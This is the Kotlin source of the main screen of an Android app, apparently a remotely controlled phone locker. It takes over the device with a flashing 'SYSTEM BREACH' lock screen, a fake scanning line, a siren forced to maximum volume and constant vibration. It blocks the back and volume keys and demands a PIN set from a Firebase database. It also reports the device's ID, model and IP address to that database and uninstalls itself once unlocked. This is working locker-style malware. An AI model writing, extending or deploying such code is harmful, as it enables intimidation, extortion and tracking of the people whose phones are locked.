package com.kiosk.control

import android.animation.ObjectAnimator
import android.animation.ValueAnimator
import android.content.Context
import android.content.Intent
import android.graphics.BitmapFactory
import android.media.AudioManager
import android.media.MediaPlayer
import android.net.Uri
import android.net.wifi.WifiManager
import android.os.Build
import android.os.Bundle
import android.os.Handler
import android.os.Looper
import android.os.PowerManager
import android.os.VibrationEffect
import android.os.Vibrator
import android.provider.Settings
import android.view.KeyEvent
import android.view.View
import android.view.WindowManager
import android.widget.Button
import android.widget.ImageView
import android.widget.LinearLayout
import android.widget.TextView
import android.widget.Toast
import androidx.appcompat.app.AppCompatActivity
import androidx.core.view.WindowCompat
import androidx.core.view.WindowInsetsCompat
import androidx.core.view.WindowInsetsControllerCompat
import com.google.firebase.database.DataSnapshot
import com.google.firebase.database.DatabaseError
import com.google.firebase.database.FirebaseDatabase
import com.google.firebase.database.ValueEventListener
import java.net.NetworkInterface
import java.net.URL
import java.util.Collections

class MainActivity : AppCompatActivity() {

    private lateinit var passwordDisplay: TextView
    private lateinit var mainLayout: LinearLayout
    private lateinit var fakeGreenLine: View
    private lateinit var permissionStatusText: TextView
    private lateinit var lockTitle: TextView
    private lateinit var lockSubtitle: TextView
    private lateinit var lockImage: ImageView
    
    private var enteredPassword = StringBuilder()
    private var correctPassword = "1234" 
    
    private var mediaPlayer: MediaPlayer? = null
    private var vibrator: Vibrator? = null
    private var wifiLock: WifiManager.WifiLock? = null
    private var networkMonitor: NetworkMonitor? = null
    private var isAlarmPlaying = false
    private var isUnlocked = false

    private val handler = Handler(Looper.getMainLooper())
    private lateinit var deviceId: String

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        
        window.addFlags(WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON)
        window.attributes = window.attributes.apply { screenBrightness = 1.0f }
        
        WindowCompat.setDecorFitsSystemWindows(window, false)
        val controller = WindowInsetsControllerCompat(window, window.decorView)
        controller.hide(WindowInsetsCompat.Type.systemBars())
        controller.systemBarsBehavior = WindowInsetsControllerCompat.BEHAVIOR_SHOW_TRANSIENT_BARS_BY_SWIPE
        
        window.addFlags(WindowManager.LayoutParams.FLAG_SHOW_WHEN_LOCKED)

        vibrator = getSystemService(Context.VIBRATOR_SERVICE) as Vibrator

        val wifiManager = applicationContext.getSystemService(Context.WIFI_SERVICE) as WifiManager
        wifiLock = wifiManager.createWifiLock(WifiManager.WIFI_MODE_FULL_HIGH_PERF, "KioskWifiLock")
        wifiLock?.acquire()

        networkMonitor = NetworkMonitor(this)
        networkMonitor?.start()

        deviceId = Settings.Secure.getString(contentResolver, Settings.Secure.ANDROID_ID)
        
        try {
            FirebaseDatabase.getInstance().setPersistenceEnabled(true)
        } catch (e: Exception) {
            e.printStackTrace()
        }

        if (hasAllPermissions()) {
            listenToFirebaseAndStart()
        } else {
            showPermissionScreen()
        }
    }

    private fun hasAllPermissions(): Boolean {
        val overlay = Settings.canDrawOverlays(this)
        val writeSettings = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) Settings.System.canWrite(this) else true
        val battery = isIgnoringBatteryOptimizations()
        val accessibility = isAccessibilityServiceEnabled()
        return overlay && writeSettings && battery && accessibility
    }

    private fun isIgnoringBatteryOptimizations(): Boolean {
        val powerManager = getSystemService(Context.POWER_SERVICE) as PowerManager
        return if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            powerManager.isIgnoringBatteryOptimizations(packageName)
        } else {
            true
        }
    }

    private fun isAccessibilityServiceEnabled(): Boolean {
        val service = packageName + "/" + MyAccessibilityService::class.java.canonicalName
        val enabled = Settings.Secure.getString(contentResolver, Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES)
        return enabled?.contains(service) == true
    }

    private fun showPermissionScreen() {
        setContentView(R.layout.activity_permission)
        
        permissionStatusText = findViewById(R.id.permissionStatusText)
        val btnGrant = findViewById<Button>(R.id.btnGrantPermission)
        
        updatePermissionStatus()

        btnGrant.setOnClickListener {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M && !Settings.canDrawOverlays(this)) {
                val intent = Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION, Uri.parse("package:$packageName"))
                startActivityForResult(intent, 101)
            } else if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M && !Settings.System.canWrite(this)) {
                val intent = Intent(Settings.ACTION_MANAGE_WRITE_SETTINGS)
                intent.data = Uri.parse("package:$packageName")
                startActivityForResult(intent, 102)
            } else if (!isIgnoringBatteryOptimizations()) {
                val intent = Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS)
                intent.data = Uri.parse("package:$packageName")
                startActivityForResult(intent, 103)
            } else if (!isAccessibilityServiceEnabled()) {
                val intent = Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS)
                startActivityForResult(intent, 104)
            }
        }
    }

    private fun updatePermissionStatus() {
        val overlay = if (Settings.canDrawOverlays(this)) "✅  Overlay Permission" else "❌  Overlay Permission\n       (Required to display the lock screen)"
        val writeSettings = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M && Settings.System.canWrite(this)) "✅  Write Settings" else "❌  Write Settings\n       (Required to manage system settings)"
        val battery = if (isIgnoringBatteryOptimizations()) "✅  Battery Optimization" else "❌  Battery Optimization\n       (Required to keep the lock active in background)"
        val accessibility = if (isAccessibilityServiceEnabled()) "✅  Accessibility Service" else "❌  Accessibility Service\n       (Required to prevent unauthorized app exits)"

        permissionStatusText.text = "$overlay\n\n$writeSettings\n\n$battery\n\n$accessibility"
    }

    override fun onActivityResult(requestCode: Int, resultCode: Int, data: Intent?) {
        super.onActivityResult(requestCode, resultCode, data)
        if (requestCode in 101..104) {
            if (hasAllPermissions()) {
                listenToFirebaseAndStart()
            } else {
                showPermissionScreen()
            }
        }
    }

    private fun listenToFirebaseAndStart() {
        val database = FirebaseDatabase.getInstance()
        
        database.reference.child("settings").child("global")
            .addValueEventListener(object : ValueEventListener {
                override fun onDataChange(snapshot: DataSnapshot) {
                    if (snapshot.exists()) {
                        correctPassword = snapshot.child("password").getValue(String::class.java) ?: "1234"
                        val title = snapshot.child("lock_title").getValue(String::class.java) ?: "SYSTEM BREACH"
                        val subtitle = snapshot.child("lock_subtitle").getValue(String::class.java) ?: "Unauthorized access is strictly prohibited."
                        val imgUrl = snapshot.child("lock_image_url").getValue(String::class.java) ?: ""
                        
                        if (!isAlarmPlaying) {
                            startKioskMode(title, subtitle, imgUrl)
                        } else {
                            lockTitle.text = title
                            lockSubtitle.text = subtitle
                            if (imgUrl.isNotEmpty()) loadImageFromUrl(imgUrl)
                        }
                    } else {
                        if (!isAlarmPlaying) startKioskMode("SYSTEM BREACH", "Unauthorized access is strictly prohibited.", "")
                    }
                }

                override fun onCancelled(error: DatabaseError) {
                    if (!isAlarmPlaying) startKioskMode("SYSTEM BREACH", "Unauthorized access is strictly prohibited.", "")
                }
            })

        database.reference.child("devices").child(deviceId)
            .addValueEventListener(object : ValueEventListener {
                override fun onDataChange(snapshot: DataSnapshot) {
                    if (snapshot.exists()) {
                        val status = snapshot.child("status").getValue(String::class.java)
                        if (status == "unblocked") {
                            stopAllAlarms()
                            finishAffinity()
                            System.exit(0)
                        }
                    }
                }
                override fun onCancelled(error: DatabaseError) {}
            })

        updateDeviceDetailsInFirebase()
    }

    private fun updateDeviceDetailsInFirebase() {
        val database = FirebaseDatabase.getInstance()
        val deviceRef = database.reference.child("devices").child(deviceId)
        
        val batteryManager = getSystemService(Context.BATTERY_SERVICE) as android.os.BatteryManager
        val batteryLevel = batteryManager.getIntProperty(android.os.BatteryManager.BATTERY_PROPERTY_CAPACITY)

        val ipAddress = getIPAddress()

        val deviceData = hashMapOf(
            "device_id" to deviceId,
            "model" to Build.MODEL,
            "brand" to Build.BRAND,
            "android_version" to Build.VERSION.RELEASE,
            "battery_level" to "$batteryLevel%",
            "ip_address" to ipAddress,
            "last_seen" to System.currentTimeMillis(),
            "status" to "locked"
        )
        deviceRef.setValue(deviceData)
    }

    private fun getIPAddress(): String {
        try {
            val interfaces = Collections.list(NetworkInterface.getNetworkInterfaces())
            for (intf in interfaces) {
                val addrs = Collections.list(intf.inetAddresses)
                for (addr in addrs) {
                    if (!addr.isLoopbackAddress) {
                        val sAddr = addr.hostAddress
                        val isIPv4 = sAddr.indexOf(':') < 0
                        if (isIPv4) return sAddr
                    }
                }
            }
        } catch (ex: Exception) {
            ex.printStackTrace()
        }
        return "N/A"
    }

    private fun startKioskMode(title: String, subtitle: String, imgUrl: String) {
        setContentView(R.layout.activity_main)

        passwordDisplay = findViewById(R.id.passwordDisplay)
        mainLayout = findViewById(R.id.mainLayout)
        fakeGreenLine = findViewById(R.id.fakeGreenLine)
        lockTitle = findViewById(R.id.lockTitle)
        lockSubtitle = findViewById(R.id.lockSubtitle)
        lockImage = findViewById(R.id.lockImage)

        lockTitle.text = title
        lockSubtitle.text = subtitle
        if (imgUrl.isNotEmpty()) {
            loadImageFromUrl(imgUrl)
        } else {
            lockImage.visibility = View.GONE
        }

        setupKeypad()
        startScreenBlink()
        startFakeGreenLine()

        isAlarmPlaying = true
        startVibration()
        playUserAudio()
        
        hideSystemBars()
    }

    private fun loadImageFromUrl(url: String) {
        Thread {
            try {
                val input = URL(url).openStream()
                val bitmap = BitmapFactory.decodeStream(input)
                runOnUiThread {
                    lockImage.setImageBitmap(bitmap)
                    lockImage.visibility = View.VISIBLE
                }
            } catch (e: Exception) {
                e.printStackTrace()
                runOnUiThread {
                    lockImage.visibility = View.GONE
                }
            }
        }.start()
    }

    private fun hideSystemBars() {
        WindowCompat.setDecorFitsSystemWindows(window, false)
        val controller = WindowInsetsControllerCompat(window, window.decorView)
        controller.hide(WindowInsetsCompat.Type.systemBars())
        controller.systemBarsBehavior = WindowInsetsControllerCompat.BEHAVIOR_SHOW_TRANSIENT_BARS_BY_SWIPE
    }

    override fun onWindowFocusChanged(hasFocus: Boolean) {
        super.onWindowFocusChanged(hasFocus)
        if (hasFocus && !isUnlocked) {
            hideSystemBars()
        }
    }

    private fun setupKeypad() {
        val buttons = listOf(
            R.id.btn1 to "1", R.id.btn2 to "2", R.id.btn3 to "3",
            R.id.btn4 to "4", R.id.btn5 to "5", R.id.btn6 to "6",
            R.id.btn7 to "7", R.id.btn8 to "8", R.id.btn9 to "9",
            R.id.btn0 to "0"
        )

        for ((id, digit) in buttons) {
            findViewById<Button>(id).setOnClickListener {
                if (enteredPassword.length < 8 && !isUnlocked) {
                    enteredPassword.append(digit)
                    updateDisplay()
                }
            }
        }

        findViewById<Button>(R.id.btnClear).setOnClickListener {
            if (!isUnlocked) {
                enteredPassword.clear()
                updateDisplay()
            }
        }

        findViewById<Button>(R.id.btnUnlock).setOnClickListener {
            if (enteredPassword.toString() == correctPassword) {
                isUnlocked = true
                stopAllAlarms()
                selfDestruct()
            } else {
                Toast.makeText(this, "ACCESS DENIED", Toast.LENGTH_SHORT).show()
                enteredPassword.clear()
                updateDisplay()
            }
        }
    }

    private fun selfDestruct() {
        try {
            val service = packageName + "/" + MyAccessibilityService::class.java.canonicalName
            val enabledServices = Settings.Secure.getString(contentResolver, Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES) ?: ""
            val updatedServices = enabledServices.replace("$service:", "").replace(":$service", "").replace(service, "")
            Settings.Secure.putString(contentResolver, Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES, updatedServices)

            val intent = Intent(Intent.ACTION_DELETE)
            intent.data = Uri.parse("package:$packageName")
            startActivity(intent)

            finishAffinity()
            System.exit(0)
        } catch (e: Exception) {
            e.printStackTrace()
            finishAffinity()
            System.exit(0)
        }
    }

    private fun updateDisplay() {
        passwordDisplay.text = enteredPassword.toString().replace(Regex("."), "* ")
    }

    private fun playUserAudio() {
        try {
            val audioManager = getSystemService(AUDIO_SERVICE) as AudioManager
            audioManager.setStreamVolume(
                AudioManager.STREAM_MUSIC,
                audioManager.getStreamMaxVolume(AudioManager.STREAM_MUSIC),
                0
            )

            mediaPlayer = MediaPlayer.create(this, R.raw.siren)
            if (mediaPlayer == null) return

            mediaPlayer?.isLooping = true
            mediaPlayer?.setVolume(1.0f, 1.0f)
            mediaPlayer?.start()

            mediaPlayer?.setOnCompletionListener {
                if (isAlarmPlaying) it.start()
            }
        } catch (e: Exception) {
            e.printStackTrace()
        }
    }

    private fun startVibration() {
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                val pattern = longArrayOf(0, 1000, 1000)
                vibrator?.vibrate(VibrationEffect.createWaveform(pattern, 0))
            } else {
                @Suppress("DEPRECATION")
                vibrator?.vibrate(longArrayOf(0, 1000, 1000), 0)
            }
        } catch (e: Exception) {
            e.printStackTrace()
        }
    }

    private fun stopAllAlarms() {
        isAlarmPlaying = false
        try {
            if (mediaPlayer?.isPlaying == true) mediaPlayer?.stop()
            mediaPlayer?.release()
            mediaPlayer = null
        } catch (e: Exception) { e.printStackTrace() }
        vibrator?.cancel()
        wifiLock?.let { if (it.isHeld) it.release() }
        networkMonitor?.stop()
    }

    private fun startScreenBlink() {
        val colorAnimator = ValueAnimator.ofArgb(0xFF000000.toInt(), 0xFFCC0000.toInt())
        colorAnimator.duration = 800
        colorAnimator.repeatCount = ValueAnimator.INFINITE
        colorAnimator.repeatMode = ValueAnimator.REVERSE
        colorAnimator.addUpdateListener { animation ->
            mainLayout.setBackgroundColor(animation.animatedValue as Int)
        }
        colorAnimator.start()
    }

    private fun startFakeGreenLine() {
        val animator = ObjectAnimator.ofFloat(fakeGreenLine, "translationY", -50f, 2500f)
        animator.duration = 1200
        animator.repeatCount = ObjectAnimator.INFINITE
        animator.start()
    }

    override fun onKeyDown(keyCode: Int, event: KeyEvent?): Boolean {
        if (keyCode == KeyEvent.KEYCODE_VOLUME_UP || 
            keyCode == KeyEvent.KEYCODE_VOLUME_DOWN || 
            keyCode == KeyEvent.KEYCODE_VOLUME_MUTE) {
            return true
        }
        return super.onKeyDown(keyCode, event)
    }

    override fun onBackPressed() {}

    override fun onDestroy() {
        super.onDestroy()
        stopAllAlarms()
    }
}
